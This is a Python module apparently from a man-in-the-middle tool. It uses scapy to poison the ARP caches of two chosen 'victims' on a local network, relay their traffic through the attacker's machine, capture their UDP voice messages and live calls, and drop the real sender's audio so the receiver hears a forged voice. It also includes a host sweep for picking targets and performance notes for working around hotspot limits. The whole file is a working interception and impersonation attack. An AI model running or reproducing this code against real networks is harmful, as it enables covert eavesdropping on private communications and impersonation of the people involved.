"""ARP-spoofing interception for the MITM.

On a switched network that forwards unicast but drops broadcast (many phone hotspots),
the passive broadcast sniff sees nothing: the sender's voice is unicast to the receiver
and never reaches the MITM. This module puts the MITM in the path - it poisons the
sender's and receiver's ARP caches so their traffic flows through this machine, captures
the UDP voice for the intercept pipeline, and forwards every frame on so the two stay
connected (key exchange and internet keep working).

Runtime needs: npcap installed, and the MITM run as ADMINISTRATOR. scapy is imported
lazily inside the methods, so the rest of the app runs (broadcast mode) with neither
scapy nor npcap present.

shortcut: the live poison/sniff is not unit-tested (it needs real NICs + npcap); the
capture->intercept glue (BroadcastListener.inject) is tested instead. Upgrade to a
packet-level integration test if this grows. Also: a managed AP with Dynamic ARP
Inspection will drop the forged replies, and this then silently captures nothing.
"""
from __future__ import annotations

import queue
import re
import threading
import time


class ArpSpoofer:
    REPOISON_SECONDS = 1.5

    def __init__(self, sender_ip: str, receiver_ip: str, port: int, on_payload,
                 log=None, iface: str | None = None, is_blocking=None,
                 call_port: int | None = None, on_call_payload=None, call_is_blocking=None):
        self.sender_ip = sender_ip
        self.receiver_ip = receiver_ip
        self.port = int(port)
        self.on_payload = on_payload          # on_payload(data: bytes, src) per captured MESSAGE datagram
        self.call_port = int(call_port) if call_port else None
        self.on_call_payload = on_call_payload  # on_call_payload(data, src) per captured LIVE-CALL datagram
        self.is_blocking = is_blocking or (lambda: False)         # message jam: drop the victim's voice
        self.call_is_blocking = call_is_blocking or (lambda: False)  # call jam: drop the real live call
        self.log = log or (lambda m, level="info": print(f"[ARP] {m}"))
        self.iface = iface
        self._running = False
        self._sniffer = None
        self._l2 = None                      # one reused L2 send socket (fast forwarding)
        self._fq = None                      # frames to relay, drained off the capture thread
        self._iq = None                      # captured voice payloads, drained off both above
        self._fwd_worker = None
        self._worker = None
        self._my_mac = self._sender_mac = self._receiver_mac = None

    def start(self) -> None:
        from scapy.all import AsyncSniffer, conf, get_if_hwaddr, getmacbyip
        self._my_mac = get_if_hwaddr(self.iface or conf.iface)
        # Prefer the OS ARP table (works on broadcast-dropping hotspots); fall back to scapy's
        # broadcast query only where the table has no entry.
        self._sender_mac = _mac_from_arp_table(self.sender_ip) or getmacbyip(self.sender_ip)
        self._receiver_mac = _mac_from_arp_table(self.receiver_ip) or getmacbyip(self.receiver_ip)
        if not self._sender_mac or not self._receiver_mac:
            raise RuntimeError(
                f"Could not resolve MAC addresses (sender={self._sender_mac}, "
                f"receiver={self._receiver_mac}). Both devices must be online on this subnet "
                f"and listed by 'ARP-scan hosts' / 'arp -a'.")
        # Capture only the redirected traffic between the two victims that now lands on MY
        # MAC. Forward ALL of it (so key exchange and internet keep working) and intercept
        # the voice (UDP <port>).
        bpf = (f"ether dst {self._my_mac} and ip and "
               f"((src host {self.sender_ip} and dst host {self.receiver_ip}) or "
               f"(src host {self.receiver_ip} and dst host {self.sender_ip}))")
        self._running = True
        # Two queues keep scapy's single capture thread free: it only re-addresses each frame
        # and enqueues it. The forward worker does the slow L2 send; the intercept worker does
        # reassembly. Either done inline would cap the capture rate and npcap would drop chunks
        # during a 60 s burst, so the receiver never reassembles.
        self._fq = queue.Queue(maxsize=100000)
        self._iq = queue.Queue(maxsize=100000)
        # One reused L2 socket for forwarding: opening a socket per packet (sendp) is too slow
        # and drops a 60 s (~700-packet) voice burst, so a long message never reassembles.
        self._l2 = conf.L2socket(iface=self.iface)
        self._fwd_worker = threading.Thread(target=self._forward_loop, daemon=True)
        self._fwd_worker.start()
        self._worker = threading.Thread(target=self._intercept_loop, daemon=True)
        self._worker.start()
        self._sniffer = AsyncSniffer(filter=bpf, prn=self._forward, store=False, iface=self.iface)
        self._sniffer.start()
        threading.Thread(target=self._poison_loop, daemon=True).start()
        self.log(f"ARP-spoofing on: {self.sender_ip} <-> {self.receiver_ip} now flow through me; "
                 f"capturing UDP {self.port}. (npcap + admin required.)", "bad")

    def _poison_loop(self) -> None:
        from scapy.all import ARP, Ether, sendp
        while self._running:
            # op=2 (reply): tell each victim that the OTHER's IP is at MY MAC. Send as an L2
            # UNICAST straight to the victim's MAC (sendp + Ether dst), NOT scapy's L3 send():
            # send() has no Ethernet layer, so scapy can't address the frame and falls back to
            # BROADCAST ("MAC ... not found. Using broadcast") - which the broadcast-dropping
            # hotspot drops, so the poison never lands and the victims are never redirected.
            sendp(Ether(dst=self._sender_mac) /
                  ARP(op=2, pdst=self.sender_ip, hwdst=self._sender_mac,
                      psrc=self.receiver_ip, hwsrc=self._my_mac),
                  iface=self.iface, verbose=False)
            sendp(Ether(dst=self._receiver_mac) /
                  ARP(op=2, pdst=self.receiver_ip, hwdst=self._receiver_mac,
                      psrc=self.sender_ip, hwsrc=self._my_mac),
                  iface=self.iface, verbose=False)
            time.sleep(self.REPOISON_SECONDS)

    def _forward(self, pkt) -> None:
        # Runs in scapy's SINGLE capture thread, so do the least possible: any slow work here
        # (the ~400 us packet rebuild + L2 send, measured, or reassembly) caps the capture rate,
        # and a 60 s voice burst then overflows npcap's buffer so the receiver loses chunks and
        # the message never reassembles. Here we only re-address the frame and hand it off; the
        # worker does the slow send and the interception.
        from scapy.all import IP, Ether
        try:
            dst_ip = pkt[IP].dst
        except Exception:
            return
        real_mac = (self._receiver_mac if dst_ip == self.receiver_ip
                    else self._sender_mac if dst_ip == self.sender_ip else None)
        if real_mac is None:
            return
        pkt[Ether].src = self._my_mac
        pkt[Ether].dst = real_mac
        try:
            self._fq.put_nowait(pkt)
        except queue.Full:
            pass

    def _forward_loop(self) -> None:
        # Off the capture thread: the slow scapy rebuild + L2 send of each redirected frame, then
        # the voice payload handed to the intercept worker. Keeps the capture thread free to drain
        # npcap so nothing is dropped during a burst.
        while self._running:
            try:
                pkt = self._fq.get(timeout=0.5)
            except queue.Empty:
                continue
            if pkt is None:
                break
            self._relay_one(pkt)

    def _relay_one(self, pkt) -> None:
        from scapy.all import IP, UDP
        voice = call = None
        try:
            if pkt.haslayer(UDP):
                dports = (pkt[UDP].dport, pkt[UDP].sport)
                payload = bytes(pkt[UDP].payload)
                if payload and self.port in dports:
                    voice = (payload, (pkt[IP].src, pkt[UDP].sport))     # a MESSAGE voice datagram
                elif payload and self.call_port is not None and self.call_port in dports:
                    call = (payload, (pkt[IP].src, pkt[UDP].sport))      # a LIVE-CALL datagram
        except Exception:
            pass
        # Jamming = NOT forwarding the victim's audio (we are in the path, so dropping IS the jam -
        # cleaner than flooding, which the hotspot drops). A message-voice jam drops message voice;
        # a call jam drops the real sender's live-call frames so the receiver hears only the MITM's
        # forgery. Key exchange and every other frame are always relayed, so the link stays up.
        drop = (voice is not None and self.is_blocking()) or (call is not None and self.call_is_blocking())
        if not drop:
            try:
                self._l2.send(pkt)
            except Exception:
                pass
        # Always capture for the MITM, even while jamming - it reads what the receiver is denied (and,
        # for a call, must keep decrypting the real audio to re-voice it).
        if voice is not None:
            try:
                self._iq.put_nowait(voice)
            except queue.Full:
                pass                          # drop the intercept copy, never the relay decision
        if call is not None and self.on_call_payload is not None:
            try:
                self.on_call_payload(*call)
            except Exception:
                pass

    def _intercept_loop(self) -> None:
        while self._running:
            try:
                item = self._iq.get(timeout=0.5)
            except queue.Empty:
                continue
            if item is None:
                break
            try:
                self.on_payload(*item)
            except Exception as exc:
                self.log(f"intercept error: {exc}", "warn")

    def stop(self) -> None:
        self._running = False
        for q in (self._fq, self._iq):        # unblock the workers so they exit
            if q is not None:
                try:
                    q.put_nowait(None)
                except queue.Full:
                    pass
        if self._sniffer is not None:
            try:
                self._sniffer.stop()
            except Exception:
                pass
            self._sniffer = None
        if self._l2 is not None:
            try:
                self._l2.close()
            except Exception:
                pass
            self._l2 = None
        self._restore()
        self.log("ARP-spoofing stopped; victim ARP caches restored.", "info")

    def _restore(self) -> None:
        from scapy.all import ARP, Ether, sendp
        if not (self._sender_mac and self._receiver_mac):
            return
        for _ in range(3):      # re-assert the correct mappings (L2 unicast) so the network heals
            sendp(Ether(dst=self._sender_mac) /
                  ARP(op=2, pdst=self.sender_ip, hwdst=self._sender_mac,
                      psrc=self.receiver_ip, hwsrc=self._receiver_mac),
                  iface=self.iface, verbose=False)
            sendp(Ether(dst=self._receiver_mac) /
                  ARP(op=2, pdst=self.receiver_ip, hwdst=self._receiver_mac,
                      psrc=self.sender_ip, hwsrc=self._sender_mac),
                  iface=self.iface, verbose=False)
            time.sleep(0.2)


def _dynamic_entries(arp_output: str, exclude: set) -> list[tuple[str, str]]:
    """Parse `arp -a` output into sorted [(ip, mac)] of dynamic entries, minus `exclude`."""
    hosts, seen = [], set()
    for ip, mac in re.findall(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9A-Fa-f-]{17})\s+dynamic", arp_output):
        if ip not in seen and ip not in exclude:
            seen.add(ip)
            hosts.append((ip, mac))
    return sorted(hosts)


def _mac_from_arp_output(ip: str, arp_output: str) -> str | None:
    """Pull `ip`'s MAC out of `arp -a` text, as scapy-style colon-lowercase, or None."""
    m = re.search(rf"{re.escape(ip)}\s+([0-9A-Fa-f-]{{17}})", arp_output)
    return m.group(1).replace("-", ":").lower() if m else None


def _mac_from_arp_table(ip: str) -> str | None:
    """Resolve `ip`'s MAC from the OS ARP table, pinging once first to populate it. Unlike
    scapy's getmacbyip this sends NO ARP broadcast, so it works on hotspots that drop
    client-to-client broadcast (which is exactly where ARP-spoofing is needed) but still
    forward the unicast ping that fills the table — the same trick sweep_hosts uses."""
    import subprocess
    CREATE_NO_WINDOW = 0x08000000
    subprocess.run(["ping", "-n", "1", "-w", "1000", ip],
                   capture_output=True, creationflags=CREATE_NO_WINDOW)
    out = subprocess.run(["arp", "-a", ip], capture_output=True, text=True,
                         creationflags=CREATE_NO_WINDOW).stdout
    return _mac_from_arp_output(ip, out)


def sweep_hosts(timeout: float = 1.2) -> list[tuple[str, str]]:
    """List live hosts (ip, mac) on the MITM's /24(s) so the user can pick the sender and
    receiver. Uses a UNICAST ping sweep + the OS ARP table, NOT scapy's ARP broadcast sweep:
    a hotspot that drops bulk broadcast also drops a 254-wide ARP burst (so arping finds
    nothing), but it forwards unicast ICMP, which the sweep uses to populate the ARP table.
    No npcap/admin needed for this (unlike the spoofing itself)."""
    import concurrent.futures
    import subprocess
    import net
    CREATE_NO_WINDOW = 0x08000000
    mine = set(net.all_ipv4()) | {"127.0.0.1"}
    targets = set()
    for ip in net.all_ipv4():
        if ip.count(".") == 3 and not ip.startswith("127."):
            prefix = ip.rsplit(".", 1)[0]
            targets.update(f"{prefix}.{h}" for h in range(1, 255))

    def _ping(ip):
        subprocess.run(["ping", "-n", "1", "-w", str(int(timeout * 1000)), ip],
                       capture_output=True, creationflags=CREATE_NO_WINDOW)

    with concurrent.futures.ThreadPoolExecutor(max_workers=96) as ex:
        list(ex.map(_ping, targets))
    out = subprocess.run(["arp", "-a"], capture_output=True, text=True,
                         creationflags=CREATE_NO_WINDOW).stdout
    return _dynamic_entries(out, mine)
